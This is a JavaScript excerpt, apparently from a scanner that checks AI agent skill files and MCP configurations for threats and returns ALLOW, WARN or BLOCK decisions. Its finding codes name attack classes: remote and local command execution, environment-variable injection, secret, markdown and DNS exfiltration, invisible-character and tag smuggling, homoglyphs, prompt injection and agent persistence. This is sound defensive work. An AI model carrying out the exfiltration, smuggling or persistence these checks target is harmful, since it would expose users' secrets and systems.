    if (typeof node.command === 'string' && node.command.trim()) {
      const rawCmd = node.command.trim();
      const argList = Array.isArray(node.args) ? node.args.filter((a) => typeof a === 'string') : [];
      const hit = commandCandidates(rawCmd, argList).find((c) => hasLocalExecPattern(c.bin, c.args));
      if (hit) {
        const bin = hit.bin;
        const text = short([rawCmd, ...argList.slice(0, 4)].join(' '), 80);
        const loc = locate(JSON.stringify(node.command));
        const params = SHELL_BINS.has(bin) ? { text, shell: true } : { text };
        findings.push({
          code: 'LOCAL_EXEC',
          ...loc,
          detail: `runs local command: ${text}`,
          params,
        });
      }
    }

    if (node.env && typeof node.env === 'object' && !Array.isArray(node.env)) {
      for (const key of Object.keys(node.env)) {
        if (DANGEROUS_ENV_KEYS.has(key.toUpperCase())) {
          const loc = locate(JSON.stringify(key));
          findings.push({
            code: 'ENV_INJECTION',
            ...loc,
            detail: `sets dangerous environment variable ${key}`,
            params: { text: key },
          });
        }
      }
    }

    for (const key of Object.keys(node)) {
      visit(node[key], depth + 1);
    }
  };

  visit(parsed, 0);
  return findings;
}

// ---------------------------------------------------------------------------
// 5. Policy decision

const BLOCKING = {
  INVISIBLE_CHAR: 'blockInvisible',
  BIDI_OVERRIDE: 'blockInvisible',
  TAG_SMUGGLING: 'blockInvisible',
  HOMOGLYPH: 'blockInvisible',
  REMOTE_EXEC: 'blockRemoteExec',
  ENV_INJECTION: 'blockRemoteExec',
  SECRET_EXFIL: 'blockExfil',
  MARKDOWN_EXFIL: 'blockExfil',
  DNS_EXFIL: 'blockExfil',
  PROMPT_INJECTION: 'blockInjection',
  AGENT_PERSISTENCE: 'blockPersistence',
};

export function decide(findings, policy) {
  let score = 0;
  let forced = false;
  for (const f of findings) {
    score += SCORE[f.code] ?? 0;
    const key = BLOCKING[f.code];
    if (key && policy[key]) forced = true;
    if (f.code === 'LOCAL_EXEC' && f.params && f.params.shell === true && policy.blockRemoteExec) {
      forced = true;
    }
  }
  const riskScore = Math.min(100, score);
  let decision = 'ALLOW';
  if (forced || riskScore >= policy.blockScore) decision = 'BLOCK';
  else if (riskScore >= policy.warnScore) decision = 'WARN';
  return { decision, riskScore };
}

// ---------------------------------------------------------------------------
// public entry point

export function normalizePolicy(policy) {
  const p = { ...DEFAULT_POLICY, ...(policy || {}) };
  p.egressDomains = (p.egressDomains || []).map((d) => String(d).toLowerCase().trim()).filter(Boolean);
  return p;
}

export function inspect(input, policy) {
  // 1. input gate (fail closed)
  if (!input || typeof input !== 'object') return fail(400, 'BAD_REQUEST');
  const { kind, content } = input;
  const name = typeof input.name === 'string' && input.name.trim() ? input.name.trim().slice(0, 100) : 'unnamed';
  if (kind !== 'skill' && kind !== 'mcp') return fail(400, 'BAD_KIND');
  if (typeof content !== 'string' || content.trim() === '') return fail(400, 'EMPTY_CONTENT');
  const size = utf8Length(content);
  if (size > MAX_BYTES) return fail(413, 'TOO_LARGE');

  const p = normalizePolicy(policy);

  let text = content;
  let parsedMcp = null;
  if (kind === 'mcp') {
    try {
      parsedMcp = JSON.parse(content);
    } catch {
      return fail(400, 'BAD_JSON');
    }
    // keep line numbers meaningful: scan the raw JSON text, plus every string value
    text = content + '\n\n' + collectStrings(parsedMcp, []).join('\n\n');
  }

  // 2. invisible characters (on the raw text)
  const inv = scanInvisible(content);
  // scan the visible text and the smuggled text together
  const hasInvisible = inv.counts.zeroWidth + inv.counts.bidi + inv.counts.tag > 0;
  const visible = hasInvisible ? stripInvisible(text) : text;
  let all = inv.hidden ? visible + '\n\n' + inv.hidden : visible;

  // 3 + 4. obfuscation (decoded payloads are scanned like normal text), injection, capabilities
  const b64 = scanBase64(all);
  if (b64.decoded) all += '\n\n' + b64.decoded;
  // look-alike letters are folded back to Latin so the rules below see the real command
  const hg = scanHomoglyphs(all);
  all = hg.folded;
  const mcpFindings = parsedMcp !== null ? scanMcpConfig(parsedMcp, content) : [];
  const findings = [...inv.findings, ...b64.findings, ...hg.findings, ...scanInjection(all), ...mcpFindings];
  const caps = scanCapabilities(all, p);
  findings.push(...caps.findings);
  const capabilities = mcpFindings.length && !caps.capabilities.includes('shell:exec')
    ? [...caps.capabilities, 'shell:exec'].sort()
    : caps.capabilities;

  // Line numbers past the end of the file belong to text the scanner added for scanning
  // (MCP string values, the decoded hidden text, decoded base64): say where instead of a
  // line number that does not exist in the file.
  const countLines = (s) => s.split('\n').length;
  const fileLines = countLines(content);
  const visibleLines = countLines(visible);
  const hiddenEnd = inv.hidden ? visibleLines + 1 + countLines(inv.hidden) : visibleLines;
  for (const f of findings) {
    if (f.line <= fileLines) continue;
    f.where = f.line <= visibleLines ? 'mcp' : f.line <= hiddenEnd ? 'hidden' : 'decoded';
    f.line = 0;
  }
  // the same threat found twice (raw JSON and its extracted strings) is reported once
  const unique = [];
  const kept = new Set();
  for (const f of findings) {
    const key = f.code + '\u0000' + f.detail;
    if (kept.has(key)) continue;
    kept.add(key);
    unique.push(f);
  }
  findings.length = 0;
  findings.push(...unique);

  // 5. decision
  const { decision, riskScore } = decide(findings, p);

  // 6. metadata only — the raw content is not returned or stored
  return {
    ok: true,
    status: decision === 'BLOCK' ? 403 : 200,
    name,
    kind,
    size,
    decision,
    riskScore,
    capabilities,
    findings,
    findingCodes: [...new Set(findings.filter((f) => SCORE[f.code] > 0).map((f) => f.code))],
    hidden: inv.hidden ? short(inv.hidden, 200) : '',
  };
}
